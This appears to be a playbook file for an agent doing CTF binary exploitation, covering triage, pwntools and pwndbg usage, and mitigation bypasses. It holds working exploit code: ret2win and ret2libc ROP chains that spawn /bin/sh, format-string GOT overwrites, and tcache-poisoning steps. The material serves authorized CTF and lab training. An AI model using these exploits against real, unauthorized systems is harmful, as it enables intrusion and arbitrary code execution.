---
name: ctf-pwn
description: CTF binary exploitation (pwn) playbook — triage an ELF, classify memory-corruption bugs (overflow, format string, UAF, off-by-one), and build working exploits with pwntools and gdb/pwndbg (cyclic/offset, ret2win, ret2libc, ROP, shellcode, libc leaks) against local or remote tubes. Use for authorized CTF pwn challenges and in-scope targets.
---

# CTF Binary Exploitation (pwn)

## 1. When to use + scope

Use this when you have a binary (usually an ELF, sometimes with a provided `libc.so.6`
and `ld.so`) that you must exploit to get code execution or leak a flag, typically
served on a remote `host:port`. The goal is almost always to pop a shell (`/bin/sh`)
or call a `win()`/flag-printing function, then read `flag.txt`.

**Scope note:** this playbook is for AUTHORIZED work only — CTF challenges you are
competing in, lab/training VMs, or targets explicitly in scope for an engagement you
are permitted to run. Do not point these techniques at systems you are not authorized
to test. Everything below assumes the sandbox's in-scope remote tube.

## 2. Methodology checklist

1. **Identify** the file: `file ./chall`, `checksec`, note arch (x86/x86-64/ARM) and libc.
2. **Recon statically**: `strings`, `objdump -d`, look for `system`, `/bin/sh`, `win`,
   `gets`, `scanf`, `read`, `printf(user_input)`, dangerous sizes.
3. **Run it** locally; map the menu/flow and where it reads input.
4. **Classify the bug** (section 4): where does attacker data overrun a boundary or
   get interpreted?
5. **Find the offset** to control (cyclic pattern → crash → `cyclic -l`).
6. **Pick a technique** based on mitigations (section 6): ret2win, shellcode, ret2libc,
   full ROP.
7. **Defeat mitigations**: leak a libc/stack/PIE address if ASLR/PIE; leak/brute canary
   if present.
8. **Build the exploit** with pwntools against `process()` first, then flip to `remote()`.
9. **Debug** every failed stage with gdb+pwndbg (`b`, `telescope`, `x`, `vmmap`).
10. **Get the flag**: `cat flag.txt` via the shell, or read whatever the win function prints.

## 3. Tools & commands

**checksec (via pwntools or pwntools CLI):**
```bash
pwn checksec ./chall            # NX, PIE, canary, RELRO, stack
# or in python: from pwn import *; ELF('./chall')
```

**Triage:**
```bash
file ./chall
strings -n 6 ./chall | grep -iE 'bin/sh|flag|system|win|%s|%x'
objdump -d -M intel ./chall | less
readelf -d ./chall              # dynamic entries, RELRO
nm ./chall | grep -i win        # symbols if not stripped
```

**Find the overflow offset (cyclic):**
```bash
pwn cyclic 200                  # emit pattern
# feed it, crash, read RSP/EIP value, then:
pwn cyclic -l 0x6161616c        # or -l faad... -> prints offset
```
In python:
```python
from pwn import *
p = process('./chall')
p.sendline(cyclic(200))
p.wait()
core = p.corefile
offset = cyclic_find(core.read(core.rsp, 8))   # or core.eip on 32-bit
log.info("offset=%d", offset)
```

**pwntools skeleton (local ⇄ remote switch):**
```python
from pwn import *

elf  = context.binary = ELF('./chall')
libc = ELF('./libc.so.6')          # if provided
context.log_level = 'info'

def conn():
    if args.REMOTE:
        return remote('127.0.0.1', 1337)   # sandbox tube to the in-scope target
    return process(elf.path)

io = conn()
# ... exploit ...
io.interactive()
```
Run local: `python xpl.py` — run remote: `python xpl.py REMOTE`.

**gdb + pwndbg:**
```bash
gdb ./chall
pwndbg> b *main+123         # or b win, b *0x401234
pwndbg> r                   # run (pass args/stdin as needed)
pwndbg> c / ni / si         # continue / step
pwndbg> telescope $rsp 20   # dump stack with pointer resolution
pwndbg> x/40gx $rsp         # raw qwords
pwndbg> vmmap               # memory map, find libc base / PIE base
pwndbg> heap / bins / vis   # heap chunks + free lists (heap bugs)
pwndbg> canary              # locate stack canary value
pwndbg> p system            # resolve address of a symbol
pwndbg> cyclic 200 / cyclic -l $rsp
```
Attach pwntools to gdb: `io = gdb.debug(elf.path, gdbscript='b *main\nc')`.

## 4. Bug classes & worked patterns

**Stack buffer overflow → ret2win** (no PIE, a `win()` exists):
```python
offset = 72
io.sendline(flat({offset: elf.sym['win']}))
# if win takes args / needs stack alignment on x86-64, add a ret gadget:
rop = ROP(elf)
pad = b'A'*offset + p64(rop.find_gadget(['ret'])[0]) + p64(elf.sym['win'])
```
Add a bare `ret` before the target on 64-bit to fix 16-byte stack alignment for
`movaps` crashes in `system`.

**ret2libc / leak + return** (NX on, no win, libc given):
```python
rop = ROP(elf)
# 1) leak a GOT entry via puts, return to main to go again
rop.puts(elf.got['puts'])
rop.call(elf.sym['main'])
io.sendline(b'A'*offset + rop.chain())
leak = u64(io.recvline().strip().ljust(8, b'\x00'))
libc.address = leak - libc.sym['puts']          # rebase libc
log.success("libc base %#x", libc.address)
# 2) second stage: system("/bin/sh")
rop2 = ROP(libc)
rop2.call(rop2.find_gadget(['ret'])[0])         # alignment
rop2.system(next(libc.search(b'/bin/sh\x00')))
io.sendline(b'A'*offset + rop2.chain())
io.interactive()
```
Or use `one_gadget ./libc.so.6` to find a single `execve("/bin/sh")` gadget and jump
straight to `libc.address + one_gadget_offset` (check its constraints).

**Format string** (`printf(user)` with no format):
```python
# leak: find your input's stack index
io.sendline(b'AAAA' + b'.%p'*10)      # count to your 0x41414141
# arbitrary read:
payload = fmtstr_payload(6, {}, write_size='byte')   # auto with pwntools
# arbitrary write (overwrite GOT -> system):
payload = fmtstr_payload(offset, {elf.got['exit']: elf.sym['win']})
io.sendline(payload)
```

**Heap: use-after-free / double-free (tcache):**
- Trace alloc/free of each menu op; in pwndbg use `heap`, `bins`, `vis_heap_chunks`.
- Classic tcache poisoning: free a chunk, overwrite its `fd` (via UAF/overflow) to a
  target address, allocate twice → second allocation lands on the target; write a
  `__free_hook`/`__malloc_hook` → `system`, or hijack a GOT entry.
- Watch glibc version: ≥2.32 uses pointer mangling on tcache `fd` (`fd ^ (addr>>12)`).

**Off-by-one / null-byte overflow:** overwrite the LSB of a saved pointer or a chunk
size field; on heap this enables "poison null byte" chunk overlap. Confirm the single
excess byte with cyclic + `telescope`.

## 5. Mitigations and how they shape the approach

| Mitigation | Check | Impact / bypass |
|---|---|---|
| **NX** (no-exec stack) | checksec | can't run shellcode on stack → use ROP / ret2libc |
| **ASLR** | OS-level | addresses randomized → need a leak (GOT/libc/stack) |
| **PIE** | checksec | ELF base randomized → leak a code pointer to rebase `elf.address` |
| **Stack canary** | checksec | overflow trips `__stack_chk_fail` → leak the canary (format str / partial read) and replace it, or avoid saved-RIP overwrite |
| **RELRO** (Full) | checksec | GOT read-only → can't overwrite GOT; target hooks / `__free_hook` / return addresses instead |

Rule of thumb: **no PIE + win() → ret2win**. **NX + libc given → leak + ret2libc /
one_gadget**. **Canary → need a leak first**. **Full RELRO → no GOT overwrite, use
heap hooks or stack control**.

## 6. Getting the flag

- A popped shell: `io.interactive()` then `cat flag.txt`, `ls`, `cat /flag*`.
- Non-interactive: append to the ROP/shell a `cat flag*` and `io.recvall()`, or
  `io.sendline(b'cat flag.txt'); print(io.recvline())`.
- A `win()` that prints the flag: just trigger it and `io.recvall()`.
- Flags usually match `CTF{...}` / `flag{...}` — grep output: `io.recvall()` then
  `re.search(rb'\w+\{.*?\}', data)`.
- Always confirm the exploit works against `remote()` before declaring success; local
  offsets/libc can differ from the server.
